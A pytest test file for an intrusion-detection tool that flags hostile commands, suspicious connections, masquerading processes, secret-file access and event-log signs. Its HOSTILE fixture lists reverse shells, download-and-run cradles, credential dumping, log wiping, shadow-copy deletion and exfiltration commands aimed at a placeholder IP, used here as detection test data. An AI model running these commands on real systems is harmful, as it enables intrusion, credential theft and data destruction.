"""Signs of a break-in: what is one, what is not, and what a hostile program could do to the watchman"""
import json
import os
import random
import socket
import subprocess
import sys
import time
from pathlib import Path

import pytest

from sysnet import beacon, block, doors, eventlog, ioc, risk, updates
from sysnet.conns import Flow, Snapshot
from sysnet.flowlog import Entry
from sysnet.i18n import TEXTS
from sysnet.probe import LINUX, WIN

B64 = "SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBi"
HOSTILE = {
    "revshell": ["bash -i >& /dev/tcp/203.0.113.9/4444 0>&1", "nc -e /bin/sh 203.0.113.9 4444", "ncat.exe 203.0.113.9 443 -e cmd.exe", "nc.traditional -lvp 4444 -e /bin/bash",
                 "socat TCP:203.0.113.9:443 EXEC:/bin/sh", "rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|sh -i 2>&1|nc 203.0.113.9 443 >/tmp/f",
                 "python3 -c 'import socket,os,pty;s=socket.socket();s.connect((\"203.0.113.9\",443));pty.spawn(\"/bin/sh\")'",
                 "powershell -nop -c \"$c=New-Object System.Net.Sockets.TCPClient('203.0.113.9',443)\""],
    "cradle": ["powershell IEX (New-Object Net.WebClient).DownloadString('http://203.0.113.9/a.ps1')", "curl -s http://203.0.113.9/x.sh | bash", "echo aGk= | base64 -d | sh",
               "certutil.exe -urlcache -split -f http://203.0.113.9/a.exe a.exe", "mshta http://203.0.113.9/a.hta", "regsvr32 /s /n /u /i:http://203.0.113.9/a.sct scrobj.dll"],
    "encoded": [f"powershell.exe -NoP -W Hidden -Enc {B64}", f"pwsh -EncodedCommand {B64}"],
    "creds": ["cat /etc/shadow", "mimikatz.exe sekurlsa::logonpasswords", r"reg save HKLM\SAM sam.hiv", "procdump64.exe -ma lsass.exe out.dmp", "cp /home/a/.ssh/id_rsa /tmp/", "python3 lazagne.py all",
              "rundll32.exe C:\\windows\\System32\\comsvcs.dll, MiniDump 624 C:\\x.dmp full"],
    "privesc": ["find / -perm -4000 -type f", "find / -perm -u=s", "getcap -r /", "chmod u+s /bin/bash", "chmod 4755 /tmp/sh", "./linpeas.sh", "whoami /priv"],
    "evasion": ["powershell Set-MpPreference -DisableRealtimeMonitoring $true", "netsh advfirewall set allprofiles state off", "systemctl stop firewalld", "ufw disable", "setenforce 0",
                "powershell Add-MpPreference -ExclusionPath C:\\"],
    "logs": ["wevtutil cl Security", "rm -f /root/.bash_history", "shred -u /var/log/auth.log", "ln -sf /dev/null /home/a/.bash_history", "journalctl --rotate --vacuum-time=1s"],
    "ransom": ["vssadmin.exe delete shadows /all /quiet", "wmic shadowcopy delete", "bcdedit /set {default} recoveryenabled No", "wbadmin delete catalog -quiet"],
    "account": ["net user hacker Pa55w0rd /add", "net localgroup administrators hacker /add", "useradd -o -u 0 toor", "usermod -aG wheel bob", "echo ssh-rsa AAAA >> /root/.ssh/authorized_keys"],
    "tunnel": ["ssh -N -R 9000:localhost:22 bob@203.0.113.9", "./chisel client 203.0.113.9:8080 R:socks", "ngrok tcp 22", "cloudflared tunnel --url localhost:80"],
    "tool": ["nmap -sS 192.168.1.0/24", "hydra -l root -P rock.txt ssh://192.168.1.1", "sudo python3 /opt/sqlmap/sqlmap.py -u x", "msfconsole -q", "python3 /opt/Responder/Responder.py -I eth0"],
    "miner": ["./xmrig -o pool.example:3333", "/tmp/.x/a -o stratum+tcp://pool.example:443 -u x", "worker --donate-level 1"],
    "exfil": ["curl --upload-file /tmp/a.zip https://transfer.sh/a.zip", "curl -F document=@/tmp/a https://api.telegram.org/bot1:x/sendDocument"],
    "remote": ["wmic /node:10.0.0.5 process call create calc.exe"],
    "looking": ["nltest /domain_trusts", "net group \"Domain Admins\" /domain"],
}
HARMLESS = ["git status", "git commit -m 'fix socket leak'", "ssh -i ~/.ssh/id_ed25519 host", "ssh-keygen -y -f /home/a/.ssh/id_rsa", "cat /home/a/.ssh/id_rsa.pub", "chmod 755 run.sh", "chmod +x a.sh", "chmod 0644 x",
            "python3 -m http.server", "curl -fsSL https://example.org -o x", "systemctl stop cups", "systemctl restart firewalld", "docker run -it debian bash", "find . -name x", "tar czf a.tgz src", "grep -n password app.py",
            "journalctl --vacuum-time=10d", "netsh wlan show interfaces", "powershell -NoProfile -Command Get-Date", "reg query HKLM\\Software", "sc query", "rm -rf build", "useradd -r -s /sbin/nologin web",
            "iptables -L", "nft list ruleset", "base64 -d file", "nc -zv host 22", "socat - UNIX-CONNECT:/x", "vssadmin list shadows", "wmic cpu get name", "net use", "bcdedit /enum", "code .", "john.txt"]


def args_of(text: str) -> list[str]:
    return ["sh", "-c", text] if any(c in text for c in "|;>") else text.split(" ")


@pytest.mark.parametrize("kind", HOSTILE)
def test_commands_of_intruders_are_recognised(kind):
    for text in HOSTILE[kind]:
        found = [h[0] for h in block.judge(args_of(text)) if h[1] > block.LOOKING]
        assert kind in found, (text, found)


def test_everyday_commands_are_left_alone():
    for text in HARMLESS:
        assert not [h for h in block.judge(args_of(text)) if h[1] > block.LOOKING], (text, block.judge(args_of(text)))


def test_slower_patterns_all_have_a_word_that_lets_them_in():
    for kind, texts in HOSTILE.items():
        for text in texts:
            line = " ".join(args_of(text))
            for k, _, a, p in block.ORDERS:
                if "^" not in p.pattern and p.search(line):
                    assert any(w in line.lower() for w in block.WORDS), (a, text)


def test_secrets_never_get_into_the_list():
    for text in ("curl -u bob:geheim https://x", "net user bob geheim /add", "sshpass -p geheim ssh x", "mysql -u root -pgeheim db", "x --password geheim", "x --api-key=geheim", "curl https://bob:geheim@x/",
                 "curl -H 'Authorization: Bearer geheim' x", "TOKEN=geheim ./x", "x -H 'X: Basic geheim'"):
        assert "geheim" not in block.mask(text), block.mask(text)
        assert all("geheim" not in str(h) for h in block.judge(text.split()))


def test_no_command_can_keep_the_service_busy():
    rng = random.Random(7)
    parts = ["a", " ", "-e ", "/dev/tcp/", "socket ", "nc ", "curl ", "|", "sh", "find ", "-perm ", "\\", "mkfifo ", "base64 -d ", "(", "\x00", "é", "iex ", "$", "'", "pass="]
    slowest = 0.0
    for _ in range(300):
        args = ["".join(rng.choice(parts) for _ in range(rng.randrange(1, 900))) for _ in range(rng.randrange(1, 8))]
        began = time.perf_counter()
        block.judge([rng.choice(["sh", "nc", "find", "powershell", "curl"]), "-c", *args])
        block.mask(" ".join(args))
        slowest = max(slowest, time.perf_counter() - began)
    for word in parts:
        began = time.perf_counter()
        block.judge(["sh", "-c", word * 6000])
        slowest = max(slowest, time.perf_counter() - began)
    assert slowest < 0.4, slowest


# -- commands put together

def event(cmd, **more):
    args = args_of(cmd)
    return {"n": 1, "at": 1000.0, "pid": 9, "exe": "", "cmd": block.mask(cmd), "hits": [list(h) for h in block.judge(args)], "from": ["sh", "php-fpm"], "line": [9, 8, 7], "root": 7, "hand": False, "install": False, **more}


def test_by_hand_is_noted_and_in_the_background_is_an_alarm():
    assert ioc.of_command(event("cat /etc/shadow"))[0].level == ioc.DANGER
    assert ioc.of_command(event("cat /etc/shadow", hand=True))[0].level == ioc.NOTE
    assert ioc.of_command(event("usermod -aG wheel x", install=True))[0].level == ioc.NOTE
    assert ioc.of_command(event("whoami")) == []


def test_looking_around_counts_only_as_a_heap():
    look = ioc.Looking()
    one = ["whoami", "uname -a", "ps aux", "ip a", "cat /etc/passwd", "sudo -l"]
    assert look.add(event("whoami")) is None and look.add(event("id")) is None and look.add(event("who")) is None
    look = ioc.Looking()
    found = [s for i, c in enumerate(one) if (s := look.add(event(c, pid=10 + i, line=[10 + i, 30 + i, 7], at=1000.0 + i)))]
    assert len(found) == 1 and found[0].who == "php-fpm" and "whoami" in found[0].what
    look = ioc.Looking()
    assert not any(look.add(event(c, at=1000.0 + 400 * i)) for i, c in enumerate(one))                  # spread over an hour
    assert not any(look.add(event(c, hand=True)) for c in one)
    look = ioc.Looking()                                                                                # many services below systemd, one question each
    assert not any(look.add(event(c, line=[9, 50 + i, 7], **{"from": ["sh", "systemd"]})) for i, c in enumerate(one))
    look = ioc.Looking()                                                                                # one service that asks everything
    assert any(look.add(event(c, line=[9 + i, 50, 7], **{"from": ["sh", "systemd"]})) for i, c in enumerate(one))
    # programs that start with the desktop ask one or two things each
    look = ioc.Looking()
    assert not any(look.add(event(c, line=[9, 8, 50 + i], **{"from": ["sh", f"app{i}"]})) for i, c in enumerate(one))


# -- connections

def flow(app="x", ip="8.8.8.8", port=443, exe="/usr/bin/x", **more):
    return Flow(app, "TCP", ip, port, exe=exe, **more)


def test_connections():
    def kind(f, peers=1, c2=False, hand=False, signed=None):
        s = ioc.of_flow(f, peers, c2, hand, signed)
        return s and (s.kind, s.level)
    assert kind(flow()) is None
    assert kind(flow(), c2=True) == ("c2", ioc.DANGER) and kind(flow(), c2=True, hand=True) == ("c2", ioc.DANGER)
    assert kind(flow(port=4444)) == ("port", ioc.DANGER) and kind(flow(port=4444, ip="192.168.1.7")) == ("port", ioc.WARN)
    assert kind(flow(port=4444), hand=True) == ("port", ioc.NOTE)
    assert kind(flow("qbittorrent", port=4444), peers=40) is None
    assert kind(flow("bash", port=443)) == ("revshell", ioc.DANGER) and kind(flow("bash", port=443), hand=True) == ("revshell", ioc.DANGER)
    assert kind(flow("bash", ip="127.0.0.1")) is None
    assert kind(flow("mshta", exe=r"C:\Windows\System32\mshta.exe")) == ("lolbin", ioc.DANGER)
    assert kind(flow(exe="/tmp/.a/x"))[0] == "loose" and kind(flow(exe="/dev/shm/x"))[0] == "loose" and kind(flow(exe="/tmp/.mount_abc/AppRun")) is None
    assert kind(flow(exe=r"C:\Users\a\AppData\Local\Temp\x.exe"))[0] == "loose" and kind(flow(exe=r"C:\Users\a\AppData\Local\Temp\x.exe"), signed=lambda p: True) is None
    assert kind(flow(port=3333)) == ("mining", ioc.WARN) and kind(flow(port=6667)) == ("irc", ioc.WARN)
    assert kind(flow(port=9999, ip="192.168.1.7")) is None


def test_open_doors():
    d = doors.Door("TCP", 4444, "nc", reach=doors.NETWORK)
    assert ioc.of_door(d, False).level == ioc.DANGER and ioc.of_door(d, True).level == ioc.NOTE
    assert ioc.of_door(doors.Door("TCP", 4444, "nc", reach=doors.SELF), False) is None
    assert ioc.of_door(doors.Door("TCP", 8000, "python3", reach=doors.NETWORK), False) is None
    assert ioc.of_door(doors.Door("TCP", 8000, "ncat", reach=doors.NETWORK), False).level == ioc.WARN


def test_control_servers_come_from_the_list(tmp_path):
    lists = risk.Lists(tmp_path, get=lambda host, path: "45.77.1.2,Possible Cobaltstrike C2 IP\n" if "C2Intel" in path else "5.6.7.8\t9\n" if "ipsum" in path else '{"cidr":"45.9.0.0/16"}')
    lists.refresh(wait=True)
    assert lists.control("45.77.1.2") and not lists.control("45.77.1.3") and not lists.control("2001:db8::1")
    assert lists.score("45.77.1.2", 443) == (10, [("r_c2", 0)])
    assert risk.parse_c2("10.0.0.1,x\n999.1.1.1,x\n<html>\n1.2.3.4.5\n8.8.8.8\n") == {0x08080808}
    w = ioc.Watchman(tmp_path, lists=lists)
    found = w.flows(Snapshot([flow("curl", ip="45.77.1.2")]))
    assert [s.kind for s in found] == ["c2"]


def test_uploads(tmp_path):
    now = [1000.0]
    u = ioc.Uploads(tmp_path, clock=lambda: now[0])

    def send(app, rate, seconds=600):
        out = []
        for _ in range(seconds // 10):
            now[0] += 10
            out += u.add([flow(app, up=rate)], 10)
        return out
    assert send("sync", 0.2e6, 3600) == []
    found = send("sync", 4e6)
    assert found and found[0].kind == "upload" and found[0].values["gb"] >= 1
    assert len(found) + len(send("sync", 4e6, 4200)) <= 4 and send("sync", 4e6, 7200) == []          # learned: the same amount is usual now


def test_regular_contacts():
    e = Entry(0, 1, True, "x", "TCP", "8.8.8.8", 4443, exe="/home/a/x")
    r = beacon.Rhythm("x", "8.8.8.8", 4443, "TCP", 60, 1, 1.0, False, list(range(0, 1200, 60)), e, verdict=beacon.BAD, why=["b_loose"])
    w = ioc.Watchman(Path("/nonexistent"))
    assert w.beacons([r])[0].values == {"seconds": 60, "n": 20}
    r.verdict = beacon.ODD
    assert w.beacons([r]) == []


# -- processes, files, memory, processor

@pytest.mark.skipif(not LINUX, reason="names of Linux")
def test_processes_that_pretend():
    assert ioc.of_process("kworker/0:1", "/home/a/.x/k", ["[kworker/0:1]"]).kind == "faked"
    assert ioc.of_process("x", "/usr/bin/x", ["[kthreadd]"]).kind == "faked"
    assert ioc.of_process("x", "/tmp/x (deleted)", ["x"]).kind == "gone" and ioc.of_process("x", "/memfd:a (deleted)", ["x"]).kind == "gone"
    assert ioc.of_process("runc", "/memfd:runc_cloned:/proc/self/exe (deleted)", ["runc", "init"]) is None
    assert ioc.of_process("firefox", "/usr/lib/firefox/firefox (deleted)", ["firefox"]) is None           # after an update
    assert ioc.of_process("sh", "/usr/bin/sh", ["sh"], "soffice.bin").kind == "office"


@pytest.mark.skipif(not WIN, reason="names of Windows")
def test_processes_that_pretend_on_windows():
    assert ioc.of_process("svchost", r"C:\Users\a\svchost.exe", []).kind == "faked" and ioc.of_process("svchost", r"C:\Windows\System32\svchost.exe", []) is None
    assert ioc.of_process("powershell", r"C:\Windows\System32\x.exe", ["powershell", "-c", "x"], "WINWORD").level == ioc.DANGER


def opened(kind="passwords", exe="/usr/lib64/firefox/firefox", **more):
    return {"n": 1, "at": 5.0, "last": 5.0, "count": 1, "kind": kind, "path": "/home/a/.mozilla/firefox/x/logins.json", "exe": exe, "name": "x", "script": "", "from": ["systemd"], "hand": False, **more}


@pytest.mark.skipif(not LINUX, reason="places of Linux")
def test_who_may_open_secrets():
    def odd(**k):
        n, s = ioc.of_file(opened(**k))
        return n, s and s.level
    assert odd() == (0, None) and odd(exe="/usr/bin/rsync") == (0, None)
    assert odd(exe="/tmp/firefox") == (2, ioc.DANGER)                                         # only called like it
    assert odd(exe="/home/a/firefox/firefox") == (2, ioc.WARN)                                # perhaps unpacked there by hand
    assert odd(exe="/usr/lib64/firefox/firefox (deleted)") == (0, None)                       # the old one runs on after an update
    assert odd(exe="/usr/lib64/firefox/firefox (other file)") == (2, ioc.DANGER)
    assert odd(exe="/usr/bin/python3.14", script="/home/a/steal.py") == (2, ioc.DANGER)
    assert odd(exe="/usr/bin/cat") == (2, ioc.DANGER) and odd(exe="/usr/bin/cat", hand=True) == (1, None)
    assert odd(kind="ssh", exe="/usr/bin/ssh") == (0, None) and odd(kind="shadow", exe="/usr/bin/sudo") == (0, None) and odd(kind="ssh", exe="/usr/bin/gimp") == (2, ioc.WARN)
    assert odd(kind="shadow", exe="/usr/bin/foo", **{"from": ["rpm", "dnf"]}) == (1, None)


def test_memory_learns_what_is_usual(tmp_path):
    class G:
        def __init__(self, name, memory):
            self.name, self.memory = name, memory
    m, total = ioc.Memory(tmp_path), 16e9
    for _ in range(130):
        assert m.add([G("browser", 2e9), G("editor", 4e8)], 50, total) == []
    found = [s for _ in range(6) for s in m.add([G("browser", 7e9), G("editor", 4e8)], 30, total)]
    assert [(s.kind, s.who, s.values["gb"], s.values["usual"]) for s in found] == [("ram", "browser", 7.0, 2.1)]
    assert [s.kind for _ in range(4) for s in m.add([G("browser", 2e9)], 3, total)] == ["lowram"]
    assert ioc.Memory(tmp_path).usual["editor"][0] >= 120                                    # kept


def test_processor_alarm_needs_minutes():
    now = [0.0]
    p = ioc.Processor(90, clock=lambda: now[0])

    def run(percent, seconds):
        hits = 0
        for _ in range(seconds // 5):
            now[0] += 5
            hits += p.update(percent)
        return hits
    assert run(20, 300) == 0 and run(100, 240) == 0 and run(20, 300) == 0
    assert run(100, 600) == 1 and run(100, 1200) == 0
    assert ioc.Processor(0).update(100) is False


# -- the list of alarms

def test_alarms_are_told_once_and_can_be_accepted(tmp_path):
    now = [1e9]
    a = ioc.Alarms(tmp_path, clock=lambda: now[0])
    s = ioc.Sign("port", ioc.DANGER, "x", "8.8.8.8:4444")
    assert a.add(s) and a.add(s) is None and a.rows[0]["count"] == 2 and len(a.unseen()) == 1
    now[0] += ioc.AGAIN + 1
    assert a.add(s)                                                                            # still there after hours
    a.see()
    assert a.unseen() == []
    a.accept(s.key)
    now[0] += ioc.AGAIN + 1
    assert a.add(s) is None and a.rows[0]["level"] == ioc.NOTE
    a.save_if(True)
    b = ioc.Alarms(tmp_path, clock=lambda: now[0])
    assert b.rows == a.rows and b.known == a.known and b.add(s) is None
    b.accept(s.key, False)
    now[0] += 90000
    assert b.add(s)["level"] == ioc.DANGER


@pytest.mark.parametrize("text", ['{"rows": [1, {"at": "x"}, {"at": 1, "last": 1, "count": 1, "level": 9}], "known": [1]}', "[]", '{"rows": {}, "known": {"a": "b"}}', "\x00", '{"rows":' + "[" * 9000])
def test_damaged_files_do_not_matter(tmp_path, text):
    for name in ("alarms", "access", "usual", "uploads"):
        (tmp_path / f"{name}.json").write_text(text, encoding="utf-8")
    w = ioc.Watchman(tmp_path)
    assert w.alarms.rows == [] and w.access.listed() == []
    w.alarms.add(ioc.Sign("port", 3, "x"))
    w.save(True)
    assert len(ioc.Watchman(tmp_path).alarms.rows) == 1


def test_answers_of_the_service_are_read_once_and_odd_ones_survived(tmp_path):
    w = ioc.Watchman(tmp_path)
    data = {"version": 1, "began": 5.0, "commands": [event("cat /etc/shadow")], "files": [opened(exe="/usr/bin/cat", count=3)], "watched": 4, "sees_commands": True}
    assert sorted(s.kind for s in w.take(data)) == ["creds", "files"] and w.take(data) == [] and w.sees_commands and w.sees_files
    assert w.access.listed()[0]["count"] == 3
    data["files"][0].update(n=2, count=5)
    w.take(data)
    assert w.access.listed()[0]["count"] == 5
    for bad in ({"commands": [1, None, {}, {"n": "x"}], "files": [3, {"path": 1}, {}]}, {"commands": [{"n": 9, "hits": [[1]], "cmd": "x"}]}, {"commands": [], "files": None}):
        w.take({"version": 1, "began": 6.0, **bad})
    assert w.take(None) == [] and not w.sees_commands


def test_every_sign_has_its_texts():
    kinds = {k for k, _, _ in block.TOOLS.values()} | {o[0] for o in block.ORDERS} | {"recon", "office", "c2", "lolbin", "loose", "port", "mining", "irc", "listen", "upload", "faked", "gone", "beacon",
                                                                                       "files", "ram", "lowram", "cpu", "revshell"}
    for k in kinds:
        assert f"i_{k}" in TEXTS and f"i_{k}_why" in TEXTS, k
    for m in (*eventlog.ON_LINUX, *eventlog.ON_WINDOWS):
        assert all(t.count("|") == 1 for t in TEXTS[f"e_{m.key}"]), m.key
    known = {x.split("=")[0] for x in TEXTS["a_kinds"][0].split("|")}
    assert known == set(block.TREASURES) | set(block.TREASURES_OF_ALL) == set(ioc.OPENERS)


# -- with the real system

@pytest.mark.skipif(not LINUX, reason="uses /proc")
def test_a_real_shell_on_a_connection_is_found():
    with socket.create_server(("127.0.0.1", 0)) as s:
        c = socket.create_connection(s.getsockname())
        p = subprocess.Popen(["/bin/sh", "-c", "sleep 5; true"], stdin=c, stdout=c, stderr=c, start_new_session=True)
        try:
            time.sleep(0.3)
            assert block.wired(p.pid) and not block.wired(os.getpid())
            d = block.describe(p.pid, block.arguments(p.pid))
            assert d["hits"][0][0] == "revshell" and not d["hand"]
        finally:
            p.kill()
            c.close()


def test_new_commands_are_noticed_without_root():
    n = ioc.Newcomers()
    n.me = -1                                                # otherwise its own children are left out
    assert n.look() == []
    words = ["sh", "-c", "sleep 3; : nmap -sS 127.0.0.1"] if LINUX else [sys.executable, "-c", "import time; time.sleep(4)", "--donate-level", "1"]
    p = subprocess.Popen(words if not LINUX else ["sh", "-c", "sleep 3 # --donate-level 1"])
    try:
        time.sleep(0.6)
        assert any(h[0] == "miner" for e in n.look() for h in e["hits"])
        assert n.look() == []
    finally:
        p.kill()


# -- event log

def line(message, comm="sshd", uid="0", priority="6", **more):
    return json.dumps({"MESSAGE": message, "_COMM": comm, "SYSLOG_IDENTIFIER": comm, "_UID": uid, "PRIORITY": priority, "__REALTIME_TIMESTAMP": "1700000000000000", **more})


def test_journal_and_what_it_means():
    text = "\n".join([line("Failed password for root from 1.2.3.4 port 22 ssh2"), line("Out of memory: Killed process 12 (x)", "kernel", "", "2", _TRANSPORT="kernel"), "rubbish", "[]", "{}",
                      line([72, 105, 300, "x"], "app", "1000", "9"), line("Failed password for root from 6.6.6.6 port 22 ssh2", "sshd", "1000")])
    e = eventlog.parse_journal(text)
    assert len(e) == 4 and [m.key if (m := eventlog.explain(x)) else "" for x in e] == ["wrong", "oom", "", ""]          # the last one was written by a user
    assert e[1].level == eventlog.CRITICAL and e[2].text == "Hi"
    rows = eventlog.summary([e[0]] * 30 + [e[1]])
    assert rows[0]["times"] == 30 and rows[0]["known_as"] == "wrong"


def test_windows_log_and_what_it_means():
    head = '"t","l","s","i","g","m"\n'
    text = head + '"1700000000000","2","Microsoft-Windows-Eventlog","1102","Security","The audit log was cleared"\n"1700000000000","4","Service Control Manager","7045","System","A service ""x"" was installed"\n"x","","","","",""\n'
    e = eventlog.parse_csv(text)
    assert [eventlog.explain(x).key for x in e] == ["log_gone", "service_new"] and all(eventlog.explain(x).attack for x in e)
    script = [eventlog.Event(1, 3, "Microsoft-Windows-PowerShell", t, 4104) for t in ("function Get-Volume { }", "IEX (New-Object Net.WebClient).DownloadString('http://x')")]
    assert [eventlog.explain(x).attack for x in script] == [False, True]
    assert eventlog.parse_csv(head + '"' + "a" * 200_000) == []
    assert eventlog.parse_csv("") == [] == eventlog.parse_csv("nonsense")


@pytest.mark.skipif(not eventlog.SUPPORTED, reason="no log")
def test_the_real_log_can_be_read():
    assert isinstance(eventlog.read(3600), list) and isinstance(eventlog.security(3600), list)


# -- updates

def test_updates_are_understood():
    dnf = "\nkernel.x86_64    6.18.3-300.fc43    updates\nvim-minimal.x86_64  2:9.1.1-1.fc43  updates\nObsoleting Packages\nold.noarch 1 updates\n"
    found = updates.parse_dnf(dnf, "FEDORA-2026-1 security Important kernel-6.18.3-300.fc43.x86_64 2026-12-30")
    assert [(u.name, u.new, u.security) for u in found] == [("kernel", "6.18.3-300.fc43", True), ("vim-minimal", "9.1.1-1.fc43", False)]
    apt = "Listing...\nopenssl/noble-security,noble-updates 3.0.13-1 amd64 [upgradable from: 3.0.13-0]\njq/noble-updates 1.7 amd64 [upgradable from: 1.6]\n"
    assert [(u.name, u.old, u.security) for u in updates.parse_apt(apt)] == [("openssl", "3.0.13-0", True), ("jq", "1.6", False)]
    assert updates.parse_flatpak("GIMP\torg.gimp.GIMP\t3.0\n--evil\t;rm\t1\n")[0].id == "org.gimp.GIMP" and len(updates.parse_flatpak("x\t;rm\t1")) == 0
    table = "\r   -\r   \\\rAd              Kimlik           Sürüm    Kullanılabilir Kaynak\r\n" + "-" * 70 + "\r\n7-Zip 23.01     7zip.7zip        23.01    24.09          winget\r\nBöse            --force x        1        2              winget\r\n\r\n2 yükseltme\r\n"
    assert [(u.name, u.id, u.old, u.new) for u in updates.parse_winget(table)] == [("7-Zip 23.01", "7zip.7zip", "23.01", "24.09")]
    got = updates.parse_windows('[{"t":"Cumulative Update (KB1)","k":"1","c":"0fa1201d-4330-4fa8-8ae9-b877473b6441","s":""},{"t":"Driver","k":"","c":"","s":""}]')
    assert [(u.new, u.security) for u in got] == [("KB1", True), ("", False)] and updates.parse_windows("no") == [] and len(updates.parse_windows('{"t":"x"}')) == 1


def test_newer_version_is_only_a_number():
    def say(tag):
        return lambda host, path: json.dumps({"tag_name": tag})
    assert updates.newer(say("v99.0.1")) == "99.0.1" and updates.newer(say("v1.0.0")) == "" and updates.newer(say("v99.0.1<script>")) == "" and updates.newer(lambda *a: "<html>") == ""
    assert updates.newer(lambda *a: "[]") == ""


def test_root_installs_only_with_fixed_words(monkeypatch, capsys):
    ran = []
    monkeypatch.setattr(block, "updater", lambda: "dnf")
    monkeypatch.setattr(block.subprocess, "run", lambda cmd, **k: ran.append(cmd) or type("R", (), {"returncode": 0})())
    for bad in (["all"], ["security", "x"], ["--installroot=/x"], ["security;id"], [""]):
        assert block.update(bad) == 1
    assert ran == [] and block.update([]) == 0 and block.update(["security"]) == 0
    assert ran[0][-4:] == ["dnf", "-y", "upgrade", "--refresh"] and ran[1][-1] == "--security" and all(c[0] == "systemd-run" for c in ran)
    monkeypatch.setattr(block, "updater", lambda: "apt-get")
    assert block.update(["security"]) == 1 and block.update([]) == 0 and ran[2][-2:] == ["apt-get", "update"]
